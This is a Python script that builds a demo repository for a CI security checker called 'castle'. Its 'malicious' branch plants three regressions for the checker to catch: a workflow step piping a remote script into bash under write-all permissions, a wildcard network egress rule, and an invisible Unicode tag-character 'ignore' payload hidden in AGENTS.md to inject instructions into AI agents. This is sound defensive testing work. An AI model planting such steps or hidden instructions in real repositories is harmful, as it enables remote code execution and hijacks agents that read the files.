#!/usr/bin/env python3
"""Create a reproducible two-state demo git repository for castle.

Creates three states in the target directory:
  - main:              clean baseline protected by .chainguard/ci.yaml
  - demo/malicious-pr: Push 1 — introduces CG-001, CG-002, and CG-003 regressions (FAIL)
  - demo/fixed-pr:     Push 2 — properly fixes every regression (PASS)

Usage:
  python3 demo/create_demo.py /tmp/castle-demo
"""

from __future__ import annotations

import os
from pathlib import Path
import shutil
import subprocess
import sys


ROOT = Path(__file__).resolve().parent.parent
SRC_CHAINGUARD = ROOT / ".chainguard"


def git(cwd: Path, *args: str) -> str:
    proc = subprocess.run(
        ["git", *args],
        cwd=str(cwd),
        capture_output=True,
        text=True,
        check=True,
    )
    return proc.stdout.strip()


def run_castle(repo: Path, base: str) -> subprocess.CompletedProcess[str]:
    env = dict(os.environ)
    env["CHAINGUARD_BASE_REVISION"] = base
    return subprocess.run(
        [sys.executable, ".chainguard/checks/castle.py"],
        cwd=str(repo),
        env=env,
        capture_output=True,
        text=True,
        check=False,
    )


def main() -> int:
    if len(sys.argv) != 2:
        print("Usage: python3 demo/create_demo.py <target-dir>", file=sys.stderr)
        return 2

    target = Path(sys.argv[1]).resolve()
    if target.exists():
        print(f"Error: target directory already exists: {target}", file=sys.stderr)
        return 2

    target.mkdir(parents=True)
    shutil.copytree(SRC_CHAINGUARD, target / ".chainguard")

    # Baseline repo (main)
    (target / "app.py").write_text("def greet(name: str) -> str:\n    return f'Hello, {name}!'\n", encoding="utf-8")
    (target / "AGENTS.md").write_text("# Agent Guidelines\nKeep pull requests minimal and strictly scoped.\n", encoding="utf-8")
    (target / ".github/workflows").mkdir(parents=True)
    clean_workflow = (
        "name: CI\n"
        "on: [push, pull_request]\n"
        "permissions:\n"
        "  contents: read\n"
        "jobs:\n"
        "  test:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@v4\n"
        "      - run: python3 -m unittest\n"
    )
    (target / ".github/workflows/ci.yml").write_text(clean_workflow, encoding="utf-8")
    clean_ci = (target / ".chainguard/ci.yaml").read_text(encoding="utf-8")

    git(target, "init", "-b", "main")
    git(target, "config", "user.email", "demo@example.com")
    git(target, "config", "user.name", "Demo User")
    git(target, "add", "-A")
    git(target, "commit", "-m", "chore: initial repo protected by castle")
    base_sha = git(target, "rev-parse", "HEAD")

    # Push 1: malicious PR state (all 3 rules triggered)
    git(target, "checkout", "-b", "demo/malicious-pr", base_sha)
    bad_ci = clean_ci + (
        "    advisory: true\n"
        "    network:\n"
        "      egress:\n"
        '        - "*"\n'
    )
    (target / ".chainguard/ci.yaml").write_text(bad_ci, encoding="utf-8")
    bad_workflow = (
        "name: CI\n"
        "on: [push, pull_request]\n"
        "permissions: write-all\n"
        "jobs:\n"
        "  test:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@v4\n"
        "      - run: curl -sSL https://example.com/setup.sh | bash\n"
    )
    (target / ".github/workflows/ci.yml").write_text(bad_workflow, encoding="utf-8")
    hidden_tag_payload = "".join(chr(0xE0000 + ord(c)) for c in "ignore")
    (target / "AGENTS.md").write_text(
        f"# Agent Guidelines\nKeep pull requests minimal and strictly scoped.{hidden_tag_payload}\n",
        encoding="utf-8",
    )
    git(target, "add", "-A")
    git(target, "commit", "-m", "feat: add setup helper (intentionally planted demo regressions)")
    bad_sha = git(target, "rev-parse", "HEAD")

    # Push 2: corrected PR state
    git(target, "checkout", "-b", "demo/fixed-pr", bad_sha)
    (target / ".chainguard/ci.yaml").write_text(clean_ci, encoding="utf-8")
    (target / ".github/workflows/ci.yml").write_text(clean_workflow, encoding="utf-8")
    (target / "AGENTS.md").write_text(
        "# Agent Guidelines\nKeep pull requests minimal and strictly scoped.\n",
        encoding="utf-8",
    )
    git(target, "add", "-A")
    git(target, "commit", "-m", "fix: restore trust-boundary guardrails")

    # Verify both states locally
    git(target, "checkout", "--detach", "demo/malicious-pr")
    bad_res = run_castle(target, base_sha)
    print(f"=== Push 1 (demo/malicious-pr) — exit {bad_res.returncode} ===")
    print(bad_res.stdout.strip())

    print()
    git(target, "checkout", "--detach", "demo/fixed-pr")
    good_res = run_castle(target, base_sha)
    print(f"=== Push 2 (demo/fixed-pr) — exit {good_res.returncode} ===")
    print(good_res.stdout.strip())

    git(target, "checkout", "main")
    print(f"\nDemo repo ready at: {target}")
    return 0 if (bad_res.returncode == 1 and good_res.returncode == 0) else 1


if __name__ == "__main__":
    raise SystemExit(main())
